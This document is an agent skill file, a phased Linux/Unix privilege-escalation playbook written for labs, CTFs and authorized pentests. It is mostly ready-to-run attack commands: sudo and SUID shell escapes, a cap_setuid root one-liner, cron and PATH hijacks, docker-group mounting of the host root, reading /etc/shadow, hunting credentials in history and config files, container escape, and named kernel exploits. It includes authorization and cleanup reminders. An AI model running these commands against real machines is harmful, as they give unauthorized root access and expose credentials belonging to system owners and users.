---
name: privesc-unix
description: Systematic Linux/Unix privilege escalation - sudo misconfigs, SUID/SGID, capabilities, cron, PATH hijack, NFS, docker group, kernel exploits, container escape basics.
---

# Linux/Unix Privilege Escalation

Systematically elevate from a low-privilege shell to root on an **authorized** Linux/Unix machine (lab, CTF, or authorized pentest box).

---

## Scope & Authorization reminder

| Rule | Detail |
|---|---|
| Authorized machines only | Only lab/CTF machines or explicitly authorized pentest boxes. Never run privesc checks on your own production systems or unrelated hosts. |
| No destructive changes | Do not delete system files, do not modify critical configs (sshd, sudoers) permanently. If you must modify, note and revert. |
| Minimal footprint | Avoid installing heavy packages; prefer built-in tools. If you must transfer a binary (linpeas), remove it after use. |
| Clean up | Remove any reverse shells, cron jobs, or files you created, unless the engagement requires persistence. |
| Log everything | Record each check and its result; needed for the report and for debugging a failed privesc. |

---

## Roadmap

```
Phase 0 Situation awareness
  → Phase 1 Automated enumeration (linpeas if available)
  → Phase 2 Manual checks (sudo, SUID, cron, capabilities, PATH, NFS, kernel)
  → Phase 3 Container escape (if in a container)
  → Phase 4 Kernel exploits
  → Phase 5 Verify root + evidence
```

---

## Phase 0 — Situation awareness

```bash
# Who am I, what can I do?
id; whoami; hostname; uname -a; cat /etc/os-release | head -3
# Can I already sudo?
sudo -n -l 2>&1 | head -20
# Network: what am I connected to?
ip addr; ip route; cat /etc/resolv.conf
# Process / user environment
ps aux | head -20; env | grep -iE "path|home|user" | head -10
# Am I in a container?
ls /.dockerenv 2>/dev/null; cat /proc/1/cgroup 2>/dev/null | grep -iE "docker|kubepods|lxc" | head -3
```

Record: OS/kernel version, current user and groups, container status.

---

## Phase 1 — Automated enumeration (linpeas)

```bash
# If linpeas is available locally or can be downloaded (lab-only)
which linpeas.sh 2>/dev/null && ./linpeas.sh -a > /tmp/linpeas_out.txt 2>&1 || echo "linpeas not available"
# Alternative: run a quick local script
```

If linpeas is unavailable, proceed with the manual checklist in Phase 2 — do NOT get stuck waiting for a tool.

---

## Phase 2 — Manual checks

### 2.1 Sudo misconfiguration

```bash
sudo -l
```

| Finding | Exploit |
|---|---|
| `(ALL) NOPASSWD: /usr/bin/find` | `sudo find . -exec /bin/sh \;` |
| `(ALL) NOPASSWD: /usr/bin/vim` | `sudo vim` then `:!/bin/sh` |
| `(ALL) NOPASSWD: /usr/bin/less` | `sudo less /etc/passwd` then `!/bin/sh` |
| `(ALL) NOPASSWD: /usr/bin/awk` | `sudo awk 'BEGIN {system("/bin/sh")}'` |
| `(ALL) NOPASSWD: /usr/bin/env` | `sudo env /bin/sh` |
| `(ALL) NOPASSWD: /usr/bin/curl` | `sudo curl file:///etc/shadow` (file read) |
| `env_keep += LD_PRELOAD` | Compile a shared object that spawns a shell, set `LD_PRELOAD` when running sudo-permitted binary |
| `secure_path` missing | PATH hijack on a sudo-permitted script (see 2.5) |
| Wildcard `*` in command | `sudo /usr/bin/zip x.zip -T --unzip-command=/bin/sh` or similar |

Check [GTFOBins](https://gtfobins.github.io/) for the exact exploit for any binary found.

### 2.2 SUID / SGID binaries

```bash
find / -perm -4000 -type f 2>/dev/null
find / -perm -2000 -type f 2>/dev/null
# Compare against a standard list — anything unusual is a candidate
```

For each unusual SUID binary, check GTFOBins. Common abuses:

```bash
# find SUID
find . -exec /bin/sh -p \;
# cp SUID
cp /bin/sh /tmp/rootsh && chmod +s /tmp/rootsh && /tmp/rootsh
# nano/vim SUID: read/write files as root
```

### 2.3 Capabilities

```bash
getcap -r / 2>/dev/null
# Interesting: cap_setuid on python/perl/node
python3 -c 'import os;os.setuid(0);os.system("/bin/sh")'
# cap_setuid on tar/gzip often leads to file read/write as root
```

### 2.4 Cron jobs

```bash
crontab -l; ls -la /etc/cron*; cat /etc/crontab; ls -la /var/spool/cron/crontabs/ 2>/dev/null
# Look for jobs run as root that reference a writable file
# If a cron job calls a script in /home/<user>/ or /tmp — hijack it
ls -la /path/to/script; echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > /path/to/script
```

### 2.5 PATH hijack

```bash
# If a SUID/root-owned binary calls another binary without an absolute path
echo $PATH
# If PATH includes a writable dir (e.g. /tmp, /home/user)
echo '/bin/sh' > /tmp/<called_binary>; chmod +x /tmp/<called_binary>
# Run the SUID binary; it executes your hijacked version
```

### 2.6 NFS

```bash
cat /etc/exports
# If "no_root_squash" is set on an export, mount it and drop a SUID binary
showmount -e <target>
mount -t nfs <target>:/<export> /mnt -o noacl
# Create a SUID bash on the mount as root from another host, then execute locally
```

### 2.7 Docker group membership

```bash
groups | grep -E "docker|lxd|lxc"
# If in docker group: mount the root filesystem into a container
docker run -v /:/host -it alpine chroot /host /bin/sh
# Or: docker run -v /:/host alpine cat /host/etc/shadow
```

### 2.8 Writable configs / services

```bash
# Writable files owned by root that run as services
find / -writable -type f -user root 2>/dev/null | head -20
# Writable service files (systemd)
ls -la /etc/systemd/system/ | grep -E "rw|write"
# Writable ld.so.preload
ls -la /etc/ld.so.preload
```

### 2.9 Credentials on disk

```bash
# SSH keys, history, config files
find / -name "*.key" -o -name "id_rsa" 2>/dev/null | head -10
cat ~/.bash_history; cat /home/*/.bash_history 2>/dev/null
grep -riE "password|passwd|pass" /var/www/*/  /etc/ 2>/dev/null | head -20
cat /var/backups/shadow.bak 2>/dev/null
```

---

## Phase 3 — Container escape (if in a container)

```bash
# Check for privileged mode
cat /proc/self/status | grep -i cap; cat /proc/1/cgroup | grep -i docker
# If privileged: read the host's block device
ls /dev/sd*; fdisk -l
# If docker socket is mounted
ls -la /var/run/docker.sock && docker -H unix:///var/run/docker.sock ps
# If sys_admin capability is present
capsh --print
# Mount host root
mount -t ext4 /dev/sda1 /mnt 2>/dev/null
```

If you can escape, escalate on the host via [Phase 2](#phase-2--manual-checks) techniques.

---

## Phase 4 — Kernel exploits

```bash
uname -r; cat /etc/os-release
searchsploit linux kernel <version> priv
# Common known kernels and exploits (use only on lab machines):
# Dirty COW (CVE-2016-5195) — kernel < 4.8.3
# Dirty Pipe (CVE-2022-0847) — kernel 5.8+
# CVE-2021-4034 (PwnKit, polkit)
# CVE-2022-2588, CVE-2023-0386
```

Compile and run the exploit only on the lab machine; if it doesn't work, revert to Phase 2 manual checks — don't burn time on a single exploit.

---

## Phase 5 — Verify root + evidence

```bash
id        # confirm uid=0
whoami    # root
cat /root/flag.txt 2>/dev/null || cat /root/root.txt 2>/dev/null
# Save evidence: proof of root access before flag capture
id > /tmp/privesc_proof.txt; whoami >> /tmp/privesc_proof.txt
```

---

## Verification

- [ ] `id` shows `uid=0` before claiming privesc success.
- [ ] Exploit path documented (which check led to which exploit).
- [ ] All artifacts (dropped binaries, cron entries) cleaned up unless persistence is authorized.
- [ ] Screenshot of `id` + flag file for the report.

---

## Common failures

| Failure | Fix / alternative |
|---|---|
| `sudo -l` requires password | Check for NOPASSWD entries only; if all require a password, focus on SUID/cron instead |
| SUID binary not exploitable | Check GTFOBins; if it's a custom binary, disassemble or fuzz it; look for `setuid()` calls |
| Capabilities show nothing useful | `getcap` may miss filesystem caps; check `/proc/*/status` for effective caps per process |
| Cron jobs all non-root | Check `/var/spool/cron/crontabs/`, `/etc/cron.d/`, `/etc/cron.daily/`, systemd timers (`systemctl list-timers`) |
| Kernel exploit fails | Kernel version may be slightly different; use `searchsploit` to find a match; or switch to a non-kernel path |
| Container escape blocked (seccomp/apparmor) | Report the hardening as a finding; check for user namespace / cgroup escape if available |
| Stuck ≥ 30 min | Re-run the checklist; try a different angle; enumerate more processes/files |
| Cleanup forgotten | Always `rm` any dropped binaries and `crontab -r` if you added a cron entry |

---

## Definition of done

- [ ] Root shell obtained and verified (`id` = uid=0).
- [ ] Exploit path documented step-by-step.
- [ ] All dropped artifacts cleaned up.
- [ ] Evidence saved for the report.
